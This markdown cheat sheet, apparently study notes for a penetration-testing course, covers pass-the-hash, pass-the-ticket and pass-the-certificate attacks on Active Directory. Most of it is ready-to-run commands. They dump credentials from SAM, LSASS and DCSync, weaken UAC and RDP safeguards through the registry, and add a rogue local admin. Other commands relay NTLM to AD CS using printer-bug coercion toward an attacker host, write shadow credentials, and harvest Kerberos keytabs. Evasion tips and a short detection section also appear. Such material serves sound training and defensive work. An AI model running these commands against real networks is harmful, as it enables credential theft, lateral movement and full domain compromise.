---
module: Password Attacks
category: cheatsheet
os:
  - linux
  - windows
tags:
  - cpts
  - password-attacks
  - pass-the-hash
  - pass-the-ticket
  - active-directory
  - kerberos
  - ntlm
  - lateral-movement
  - pass-the-certificate
---

# Pass-the-Hash (PtH), Pass-the-Ticket (PtT) & Pass the Certificate Cheat Sheet

> **Scope:** lateral movement and credential reuse in Active Directory. Placeholders: `$HASH`, `$TARGET`, `$USER`, `$DOMAIN`, `$KEYTAB`, `$CCACHE`.

**Related:** [[Windows — Password Attacks Cheatsheet]] · [[Linux — Password Attacks Cheatsheet]] · [[Network Services — Password Attacks Cheatsheet]] · [[Password Attacks - Assessment Cheatsheet|Password Attacks - Assessment Cheatsheet]]

---

## 0. Concepts

**Pass-the-Hash** ([T1550.002](https://attack.mitre.org/techniques/T1550/002/)): authenticate with the NT hash of a password instead of the plaintext. NTLM never needs the plaintext — the hash *is* the credential — and it stays valid until the password changes. No cracking required.

**Pass-the-Ticket** ([T1550.003](https://attack.mitre.org/techniques/T1550/003/)): reuse a stolen Kerberos ticket (TGT or service ticket) to move laterally instead of an NTLM hash.

**Pass-the-Key / OverPass-the-Hash**: convert a Kerberos key (RC4/HMAC-MD5, AES128, AES256) into a full TGT. Kerberos-native, so it survives environments where NTLM is disabled — and it looks like normal Kerberos traffic on the wire.

**Pass-the-Certificate**: [PKINIT](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pkca/d0cf1763-3541-4008-a75f-a577fa5e8c5b), short for `Public Key Cryptography for Initial Authentication`, is an extension of the Kerberos protocol that enables the use of public key cryptography during the initial authentication exchange. It is typically used to support user logons via smart cards, which store the private keys. `Pass-the-Certificate` refers to the technique of using X.509 certificates to successfully obtain `Ticket Granting Tickets (TGTs)`. This method is used primarily alongside [attacks against Active Directory Certificate Services (AD CS)](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf), as well as in [Shadow Credential](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/f70afbcc-780e-4d91-850c-cfadce5bb15c) attacks.

Three practical rules that govern all of the below:

1. **PtH/PtT gives you the target account's access, nothing more.** The account must be a local admin on the destination (or hold the right service principal) for most execution methods.
2. **NTLM auth to a Kerberos service is an authentication downgrade** and is trivially visible to defenders. Prefer PtT/OverPass-the-Hash where you can.
3. **PtH produces network logons (type 3)**, which do not carry delegated credentials — no double-hop to further hosts from that session.

---

## 1. Getting the Material First

Nothing below works without a hash or ticket. Common sources (see also [[Windows — Password Attacks Cheatsheet]] and [[Linux — Password Attacks Cheatsheet]] for local extraction workflows):

```bash
# Remote SAM/LSA + cached creds (needs local admin or DCSync rights)
impacket-secretsdump "$DOMAIN/$USER:$PASS@$TARGET"
impacket-secretsdump "$DOMAIN/$USER"@$TARGET -hashes ":$HASH"

# DCSync (needs replication rights)
impacket-secretsdump "$DOMAIN/$USER:$PASS@$DC" -just-dc-ntlm

# Local: registry hives
reg save HKLM\SAM sam.hiv & reg save HKLM\SYSTEM system.hiv
impacket-secretsdump -sam sam.hiv -system system.hiv LOCAL

# Local: LSASS
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
pypykatz lsa minidump lsass.dmp
```

Then enumerate reachable targets and validate the hash before spraying it:

```bash
netexec smb $TARGET -u "$USER" -H "$HASH" --local-auth
netexec smb $TARGET -u "$USER" -H "$HASH" -d "$DOMAIN" --shares
```

---

## 2. Hash & Key Formats

| Material | Where you get it | Format | Used for |
| --- | --- | --- | --- |
| NT hash | `sekurlsa::logonpasswords`, `secretsdump` | `aad3b435b51404eeaad3b435b51404ee:64f12cdd...` (LM often empty/`aad3b...`) | PtH |
| RC4 / `rc4_hmac_nt` | `sekurlsa::ekeys` | 32 hex chars | Pass-the-Key, ticket forging |
| AES256 / `aes256_cts_hmac_sha1` | `sekurlsa::ekeys`, keytab | 64 hex chars | Pass-the-Key (preferred), keytab abuse |
| DES | `sekurlsa::ekeys` | 16 hex chars | Legacy domains |
| TGT / TGS | `sekurlsa::tickets /export`, `Rubeus dump`, ccache | `.kirbi` or base64 | PtT |

Impacket takes `-hashes LM:NT`. Pass an empty LM (`-hashes :$HASH`) unless you actually have one.

```bash
# Impacket: empty LM, correct form
impacket-psexec "$DOMAIN/$USER"@$TARGET -hashes ":$HASH"
```

---

## 3. The UAC Problem with Local Accounts

UAC remote restrictions strip local users of their elevated token over the network. Consequence: **PtH with a *local* admin account fails against SMB/WMI by default**, even with valid creds.

Fix on the target (requires admin, or a registry write via an already-working channel):

```powershell
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```

Notes:

- This only affects **local** accounts. Domain accounts and the built-in `Administrator` (RID 500) are exempt.
- `--local-auth` tells the tool *how* to authenticate; it does not bypass UAC on its own.
- Background: [SpecterOps — Pass the Hash is Dead, Long Live LocalAccountTokenFilterPolicy](https://specterops.io/blog/2017/03/16/pass-the-hash-is-dead-long-live-localaccounttokenfilterpolicy/).

---

## 4. PtH — Tool Reference

All examples assume `$HASH` is the NT hash of `$USER`.

### 4.1 Mimikatz — `sekurlsa::pth` (Windows, needs elevation)

Starts a process under the impersonated context. `privilege::debug` requires an elevated shell.

| Parameter | Meaning |
| --- | --- |
| `/user` | Account to impersonate |
| `/rc4` or `/ntlm` | NT hash |
| `/domain` | Domain; use `.`, `localhost`, or the hostname for local accounts |
| `/run` | Program to launch (defaults to `cmd.exe`) |

```powershell
mimikatz.exe "privilege::debug" "sekurlsa::pth /user:$USER /rc4:$HASH /domain:$DOMAIN /run:cmd.exe" exit
```

Then, in the spawned window, reach the target with anything that speaks NTLM (`dir \\$TARGET\c$`, `Enter-PSSession`, `net use`).

### 4.2 Invoke-TheHash (Windows, PowerShell, no elevation)

[Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash) does WMI and SMB command execution over .NET `TCPClient`.

Parameters: `-Target`, `-Username`, `-Domain` (omit for local / use `user@domain`), `-Hash` (`LM:NTLM` or `NTLM`), `-Command` (omit to just test WMI access).

```powershell
# SMB
Invoke-SMBExec -Target $TARGET -Domain $DOMAIN -Username $USER -Hash $HASH `
  -Command "net user mark Password123 /add && net localgroup administrators mark /add" -Verbose

# WMI
Invoke-WMIExec -Target DC01 -Domain $DOMAIN -Username $USER -Hash $HASH `
  -Command "powershell -e <BASE64>"
```

`Invoke-WMIExec` needs admin on the target; `Invoke-SMBExec` is often noisier and slower but more forgiving.

### 4.3 Impacket (Linux)

```bash
impacket-psexec   "$DOMAIN/$USER"@$TARGET -hashes ":$HASH"
impacket-smbexec  "$DOMAIN/$USER"@$TARGET -hashes ":$HASH"
impacket-wmiexec  "$DOMAIN/$USER"@$TARGET -hashes ":$HASH"
impacket-atexec   "$DOMAIN/$USER"@$TARGET -hashes ":$HASH" "whoami"
impacket-mssqlclient "$DOMAIN/$USER"@$TARGET -hashes ":$HASH" -windows-auth
impacket-smbclient "$DOMAIN/$USER"@$TARGET -hashes ":$HASH"
```

| Tool | Transport | Artifacts left |
| --- | --- | --- |
| `psexec` | SMB + service | Service + `PSEXESVC.exe` on disk; SYSTEM context |
| `smbexec` | SMB + service | Service; semi-interactive, noisy |
| `wmiexec` | WMI/DCOM | Minimal on disk; semi-interactive; no service |
| `atexec` | Task Scheduler | Scheduled task; no interactive shell |
| `smbclient` | SMB | File access only |

`psexec`/`smbexec` run as SYSTEM. `wmiexec`/`atexec` run as the impersonated user. Prefer `wmiexec` when you want low disk footprint.

### 4.4 NetExec (Linux)

```bash
# Validate hash / list shares
netexec smb $TARGET -u "$USER" -H "$HASH" --local-auth --shares

# Command execution
netexec smb $TARGET -u "$USER" -H "$HASH" -x "whoami /all"
netexec smb $TARGET -u "$USER" -H "$HASH" -X "Get-Process"   # PowerShell

# Spray a subnet, stop on success
netexec smb 172.16.1.0/24 -u "$USER" -H "$HASH" --local-auth --continue-on-success

# Modules
netexec smb $TARGET -u "$USER" -H "$HASH" -M lsassy
```

### 4.5 Evil-WinRM (Linux)

```bash
evil-winrm -i $TARGET -u "$USER" -H "$HASH"
evil-winrm -i $TARGET -u "$USER" -H "$HASH" -s ./scripts -e ./exe
```

Requires WinRM (5985/5986) and the account in `Remote Management Users` or local admins.

---

## 5. PtH over RDP

```bash
xfreerdp /v:$TARGET /u:$USER /pth:$HASH /d:$DOMAIN
```

Or from Windows: `mstsc /v:$TARGET /restrictedAdmin`.

Requirements:

- **Restricted Admin Mode enabled on the target** — off by default.

Enable via registry:

```powershell
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f
```

(`DisableRestrictedAdmin = 0` → Restricted Admin **enabled**.)

- NLA available, account is local admin on the target.
- Caveat: Restricted Admin does not delegate credentials, so no network access to shares/other hosts from inside the session. CredSSP/`/pth` also fails against hosts with Restricted Admin explicitly disabled.

---

## 6. Pass-the-Key / OverPass-the-Hash

Turns a key into a real TGT. Developed by Benjamin Delpy and Skip Duckwall ([Abusing Microsoft Kerberos — Sorry You Guys Don't Get It](https://www.slideshare.net/gentilkiwi/abusing-microsoft-kerberos-sorry-you-guys-dont-get-it/18)); implemented in Rubeus by Will Schroeder.

```cmd
mimikatz.exe
privilege::debug
sekurlsa::ekeys
```

**Mimikatz (needs elevation):**

```powershell
mimikatz.exe "privilege::debug" "sekurlsa::pth /domain:$DOMAIN /user:$USER /ntlm:$HASH" exit
```

**Rubeus (no elevation needed):**

```cmd
Rubeus.exe asktgt /domain:$DOMAIN /user:$USER /aes256:$AES256KEY /nowrap
Rubeus.exe asktgt /domain:$DOMAIN /user:$USER /rc4:$HASH /ptt
Rubeus.exe asktgt /domain:$DOMAIN /user:$USER /aes128:$AES128KEY /ptt
```

**Impacket:**

```bash
impacket-getTGT "$DOMAIN/$USER" -aesKey "$AES256KEY"
impacket-getTGT "$DOMAIN/$USER" -hashes ":$HASH"
export KRB5CCNAME=$(pwd)/"$USER".ccache
```

Notes:

- Domains at functional level 2008+ negotiate AES by default. Submitting an RC4 key instead of AES256 is flagged as an **encryption downgrade** — prefer `/aes256` when you have it.
- On Windows 10/11, `sekurlsa::ekeys` on some builds reports every key as `des_cbc_md4`, and tickets exported by `sekurlsa::tickets /export` then fail to work. Generate fresh tickets from the keys, or dump with Rubeus instead.

---

## 7. PtT — Ticket Handling

### 7.1 Export

```cmd
:: Mimikatz — writes .kirbi files into cwd
mimikatz.exe "privilege::debug" "sekurlsa::tickets /export" exit

:: Rubeus — base64 to stdout, no disk artifacts
Rubeus.exe dump /nowrap
Rubeus.exe dump /service:krbtgt /nowrap
```

A ticket whose service is `krbtgt` is the account's TGT — highest value. `Rubeus triage` lists cached tickets and their sessions.

### 7.2 Convert `.kirbi` ↔ base64

```powershell
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$KIRBI"))
```

```bash
base64 -d ticket.b64 > ticket.kirbi
```

### 7.3 Inject

```cmd
:: Rubeus — file, base64, or into a specific logon session
Rubeus.exe ptt /ticket:$KIRBI
Rubeus.exe ptt /ticket:<BASE64>
Rubeus.exe ptt /ticket:$KIRBI /luid:0x3e7

:: Mimikatz
mimikatz.exe "privilege::debug" "kerberos::ptt C:\path\$KIRBI" exit
```

`kerberos::ptt` loads the ticket into the *current* logon session. To avoid losing it when the shell exits, launch the shell from Mimikatz:

```cmd
mimikatz.exe "privilege::debug" "kerberos::ptt C:\path\$KIRBI" "misc::cmd" exit
```

**Check what's loaded before connecting:** `klist`. Confirm the SPN matches the service you're hitting and that the validity window is current.

### 7.4 Sacrificial logon session (Rubeus `createnetonly`)

Creates a new logon session (type 9) and process, so injecting tickets doesn't wipe the TGTs of your existing session. Functional equivalent of `runas /netonly`. `/show` makes the window visible.

```cmd
Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
Rubeus.exe asktgt /user:$USER /domain:$DOMAIN /aes256:$AES256KEY /ptt /luid:0x<LUID>
```

### 7.5 PtT for PowerShell Remoting

```cmd
mimikatz.exe "privilege::debug" "kerberos::ptt C:\path\$KIRBI" exit
powershell
Enter-PSSession -ComputerName DC01
```

Second hop from the remote session needs a **forwarded TGT**; without it, resource access from inside the PSSession returns Access Denied.

### 7.6 Adjacent forging primitives

| Technique | Command | Needs |
| --- | --- | --- |
| Golden ticket | `kerberos::golden /domain /sid /krbtgt /user /ptt` | `krbtgt` hash |
| Silver ticket | `kerberos::silver /service /rc4 /sid /target /ptt` | service account hash |
| Diamond / Sapphire | `Rubeus.exe diamond /tgtdeleg` | any user context |
| S4U2Self / RBCD | `Rubeus s4u`, `getST.py` | delegation config |

---

## 8. Linux-Side Kerberos Abuse

### 8.1 Recon — is the box domain-joined?

```bash
realm list
ps -ef | grep -i "winbind\|sssd"
cat /etc/krb5.conf
env | grep -i krb5
```

`winbindd` or `sssd` running means AD integration and ticket management are in play. `realm list` shows configured realms.

### 8.2 Hunt for keytabs and ccaches

```bash
find / -name '*keytab*' -ls 2>/dev/null
find / -name 'krb5cc_*' 2>/dev/null
find /tmp /var/tmp -type f -name 'ccache*' 2>/dev/null
```

Also check for automation that refreshes tickets — cron jobs are a common source of readable keytabs and ccaches:

```bash
crontab -l; cat /etc/crontab; ls -la /etc/cron.*/*
cat /etc/sssd/sssd.conf
ls -la /var/lib/samba/private/
```

### 8.3 Keytab abuse

```bash
klist -k -t $KEYTAB                          # principals + timestamps
kdestroy                                     # clear existing tickets first
kinit $PRINCIPAL -k -t $KEYTAB               # impersonate
python3 /opt/keytabextract.py $KEYTAB        # [KeyTabExtract](https://github.com/sosdave/KeyTabExtract)
```

KeyTabExtract yields the NTLM hash plus AES128/AES256 keys — NT hash for PtH, AES keys for ticket forging or offline cracking.

### 8.4 ccache abuse

```bash
cp /tmp/krb5cc_647401106_I8I133 .
export KRB5CCNAME=/root/krb5cc_647401106_I8I133
klist
impacket-wmiexec dc01 -k -no-pass
```

Check "Valid starting" / "Expires" — expired ccaches are useless, and ccaches mutate on login/logout.

```bash
# Convert ccache → kirbi for Windows use, or the reverse
impacket-ticketConverter krb5cc_647401106_I8I133 julio.kirbi
impacket-ticketConverter julio.kirbi krb5cc_out
```

### 8.5 Evil-WinRM over Kerberos

```bash
sudo apt-get install krb5-user -y
evil-winrm -i dc01 -r $DOMAIN
```

### 8.6 Linikatz

[Linikatz](https://github.com/CiscoCXSecurity/linikatz) is Cisco's AD-credential harvester for UNIX — Mimikatz's logic applied to Linux, pulling keytabs, ccaches and secrets from SSSD/winbind/Samba/`/etc` state.

```bash
wget https://raw.githubusercontent.com/CiscoCXSecurity/linikatz/master/linikatz.sh
/opt/linikatz.sh
```

---

## 9. Verification, Cleanup & OpSec

### Verification

```bash
# Confirm ticket/ccache context
klist
```

```cmd
:: Windows: confirm injected tickets
klist
whoami
hostname
```

```bash
# Confirm remote access with the reused material
netexec smb $TARGET -u "$USER" -H "$HASH" --shares
evil-winrm -i $TARGET -u "$USER" -H "$HASH"
```

### Cleanup

```bash
klist purge          # Windows: drop all tickets from the session
kdestroy             # Linux: destroy ccache
unset KRB5CCNAME
```

- Remove `PSEXESVC.exe`, leftover services, scheduled tasks, and any added local admin (`net localgroup administrators mark /delete`).
- Mimikatz writes to disk and gets flagged — run from memory or rename/obfuscate the binary; `Invoke-TheHash`, Rubeus `asktgt`, and Impacket `wmiexec` leave far less behind.
- Prefer `/nowrap` (Rubeus) and stdout-based workflows to avoid `.kirbi` files on disk.
- Use `createnetonly` so you don't destroy your own session's tickets.
- Note clock skew: Kerberos tolerates ~5 minutes. Sync (`sudo ntpdate $DC`) before blaming the ticket.

---
## 10. Pass the Certificate

### AD CS NTLM Relay Attack (ESC8)

ESC8—as described in the [Certified Pre-Owned paper](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)—is an NTLM relay attack targeting an ADCS HTTP endpoint. ADCS supports multiple enrollment methods, including web enrollment, which by default occurs over HTTP. A certificate authority configured to allow web enrollment typically hosts the following application at /CertSrv.

Attackers can use Impacket’s [ntlmrelayx](https://github.com/fortra/impacket/blob/master/examples/ntlmrelayx.py) to listen for inbound connections and relay them to the web enrollment service using the following command:

```bash
impacket-ntlmrelayx -t http://<web-enrollment-service-machine-ip>/certsrv/certfnsh.asp --adcs -smb2support --template KerberosAuthentication
```

**Note:** The value passed to `--template` may be different in other environments. This is simply the certificate template which is used by Domain Controllers for authentication. This can be enumerated with tools like [certipy](https://github.com/ly4k/Certipy).

One way to force machine accounts to authenticate against arbitrary hosts is by exploiting the [printer bug](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py). This attack requires the targeted machine account to have the `Printer Spooler` service running. The command below forces `10.129.234.109 (DC01)` to attempt authentication against `10.10.16.12 (attacker host)`:

```bash
python3 printerbug.py INLANEFREIGHT.LOCAL/wwhite:"package5shores_topher1"@10.129.234.109 10.10.16.12
```

We can now perform a `Pass-the-Certificate` attack to obtain a TGT as `DC01$`. One way to do this is by using [gettgtpkinit.py](https://github.com/dirkjanm/PKINITtools/blob/master/gettgtpkinit.py). First, let's clone the repository and install the dependencies:

```bash
git clone https://github.com/dirkjanm/PKINITtools.git && cd PKINITtools python3 -m venv .venv
source .venv/bin/activate
pip3 install -r requirements.txt
```

**Note:** If you encounter error stating `"Error detecting the version of libcrypto"`, it can be fixed by installing the [oscrypto](https://github.com/wbond/oscrypto) library.

```bash
pip3 install -I git+https://github.com/wbond/oscrypto.git
```

```bash
python3 gettgtpkinit.py -cert-pfx ../krbrelayx/DC01\$.pfx -dc-ip 10.129.234.109 'inlanefreight.local/dc01$' /tmp/dc.ccache
```

Once we successfully obtain a TGT, we're back in familiar Pass-the-Ticket (PtT) territory. As the domain controller's machine account, we can perform a DCSync attack to, for example, retrieve the NTLM hash of the domain administrator account:

```bash
export KRB5CCNAME=/tmp/dc.ccache
impacket-secretsdump -k -no-pass -dc-ip 10.129.234.109 -just-dc-user Administrator 'INLANEFREIGHT.LOCAL/DC01$'@DC01.INLANEFREIGHT.LOCAL
```

### Shadow Credentials (msDS-KeyCredentialLink)

[Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab) refers to an Active Directory attack that abuses the [msDS-KeyCredentialLink](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/f70afbcc-780e-4d91-850c-cfadce5bb15c)attribute of a victim user. This attribute stores public keys that can be used for authentication via PKINIT. In BloodHound, the `AddKeyCredentialLink` edge indicates that one user has write permissions over another user's `msDS-KeyCredentialLink` attribute, allowing them to take control of that user.

We can use [pywhisker](https://github.com/ShutdownRepo/pywhisker) to perform this attack from a Linux system. The command below generates an `X.509 certificate` and writes the `public key` to the victim user's `msDS-KeyCredentialLink` attribute:

```bash
pywhisker --dc-ip 10.129.234.109 -d INLANEFREIGHT.LOCAL -u wwhite -p 'package5shores_topher1' --target jpinkman --action add
```

Once a pfx file was created with a password we can get a valid TGT as the victim:

```bash
python3 gettgtpkinit.py -cert-pfx ../eFUVVTPf.pfx -pfx-pass 'bmRH4LK7UwPrAOfvIx6W' -dc-ip 10.129.234.109 INLANEFREIGHT.LOCAL/jpinkman /tmp/jpinkman.ccache
```

We can then use PTT


### No PKINIT?

In certain environments, an attacker may be able to obtain a certificate but be unable to use it for pre-authentication as specific victims (e.g., a domain controller machine account) due to the KDC not supporting the appropriate EKU. The tool [PassTheCert](https://github.com/AlmondOffSec/PassTheCert/) was created for such situations. It can be used to authenticate against LDAPS using a certificate and perform various attacks (e.g., changing passwords or granting DCSync rights). This attack is outside the scope of this module but is worth reading about [here](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html).

---
## 11. Detection Notes

Useful for both blue-team tuning and knowing what will get you caught.

| Signal | Where |
| --- | --- |
| Logon type 3 with NTLM to a host the user doesn't normally touch | 4624 (`AuthenticationPackage: NTLM`) |
| Type 9 logon | 4624 — sacrificial process |
| Explicit credential use | 4648 |
| Service creation + `PSEXESVC` | 7045, 4697 |
| LSASS access by non-`lsass.exe` | Sysmon 10 |
| `4768`/`4769` with RC4 when AES is expected | DC security log — downgrade |
| Ticket for a host with no prior interactive logon | 4768/4769 correlation |
| Task Scheduler-created tasks | 4698 |

Controls that actually break these paths: NTLM disabled or restricted via `RestrictNTLM*` policy, Protected Users group (no NTLM, no RC4, no delegation), Credential Guard, LSA protection (`RunAsPPL`), Restricted Admin off, and LAPS for local admin uniqueness.

---

## 12. Pitfalls & Troubleshooting

| Symptom                                    | Cause                                                                                 |
| ------------------------------------------ | ------------------------------------------------------------------------------------- |
| `STATUS_LOGON_FAILURE` with a valid hash   | Local account + UAC restrictions → set `LocalAccountTokenFilterPolicy`                |
| Auth succeeds, command execution denied    | Account isn't local admin / not in `Remote Management Users`                          |
| `Access Denied` on a second hop            | Type 3 logon has no delegated creds → PtT with a forwarded TGT, or pivot              |
| `KRB_AP_ERR_SKEW`                          | Clock drift >5 min                                                                    |
| Ticket loads, everything still denied      | Wrong SPN, expired ticket, or ticket for a different service class                    |
| `sekurlsa::ekeys` shows only `des_cbc_md4` | Known Mimikatz/Win10 bug — use Rubeus                                                 |
| `impacket-wmiexec -k` hangs                | Missing/invalid `KRB5CCNAME`, or SPN mismatch (`-k` needs a valid ccache, not a hash) |
| RDP `pth` refused                          | Restricted Admin disabled on target                                                   |
| WinRM 5985 closed                          | WinRM not enabled — PtH can't fix that                                                |

---

## 13. References

- MITRE ATT&CK — [T1550.002 Use Alternate Authentication Material: Pass the Hash](https://attack.mitre.org/techniques/T1550/002/), [T1550.003 Pass the Ticket](https://attack.mitre.org/techniques/T1550/003/)
- [Mimikatz](https://github.com/gentilkiwi) · [Rubeus](https://github.com/GhostPack/Rubeus) · [Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [Impacket](https://github.com/SecureAuthCorp/impacket) — `psexec`, `smbexec`, `wmiexec`, `atexec`, `getTGT`, `ticketConverter`
- [NetExec](https://www.netexec.wiki/) · [evil-winrm](https://github.com/Hackplayers/evil-winrm)
- [KeyTabExtract](https://github.com/sosdave/KeyTabExtract) · [Linikatz](https://github.com/CiscoCXSecurity/linikatz)
- [ccache definition](https://web.mit.edu/kerberos/krb5-1.12/doc/basic/ccache_def.html) · [RHEL Windows Integration Guide](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/windows_integration_guide/ch-configuring_authentication)
- [Logon type reference](https://eventlogxp.com/blog/logon-type-what-does-it-mean/)
